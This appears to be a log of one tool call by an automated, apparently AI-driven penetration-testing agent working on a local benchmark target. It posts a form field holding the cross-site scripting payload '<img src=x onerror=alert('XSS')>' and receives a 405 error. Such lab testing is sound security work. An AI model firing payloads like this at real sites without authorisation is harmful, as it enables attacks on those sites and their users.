# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: tool-call-0a22c4dfa5d5e94de10ad60c
- **Identifier**: post_page_form

## Parameters

### Parsed Parameters (YAML)

``````````yaml
concurrent: 5
delay-seconds: 0
form:
    name: <img src=x onerror=alert('XSS')>
fuzztag: false
https: auto
max-body-size: 4096
max-requests: 100
method: POST
query: {}
redirect-times: 3
runtime_id: 017028cb-0f9f-48fc-9a8f-bd3499394957
timeout: 10
url: http://127.0.0.1:32973/page
variables: {}
``````````

## Execution Result Preview

``````````
RESULT:
{
  "artifact_error": null,
  "body_size": 178,
  "duration_ms": 18,
  "filter_reason": "",
  "filtered": false,
  "keyword": "",
  "keyword_match_count": 0,
  "redirect_count": 0,
  "regexp": "",
  "regexp_match_count": 0,
  "regexp_valid": true,
  "request_built": true,
  "request_completed": true,
  "request_sent": true,
  "response_received": true,
  "status_code": 405,
  "transport_error": null
}

OBSERVATIONS:
[info] request: POST http://127.0.0.1:32973/page
[info] request packet (297 bytes):
POST /page HTTP/1.1
Host: 127.0.0.1:32973
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

name=%3Cimg+src%3Dx+onerror%3Dalert%28%27XSS%27%29%3E
[info] response: HTTP/1.0 405 METHOD NOT ALLOWED (body size: 178)
[info] response packet (376 bytes):
HTTP/1.0 405 METHOD NOT ALLOWED
Content-Type: text/html; charset=utf-8
Allow: HEAD, OPTIONS, GET
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Tue, 01 Dec 2026 09:58:44 GMT
Content-Length: 178

<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 3.2 Final//EN">
<title>405 Method Not Allowed</title>
<h1>Method Not Allowed</h1>
<p>The method is not allowed for the requested URL.</p>



ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/xbow104/run_20261201-153931_pid578303/aispace/24_session_20261201_01702/task_react-http12700132973the_main_goal_i-3MrqTOmC/tool_calls/9_do_http_request_post_page_form/manifest.json)
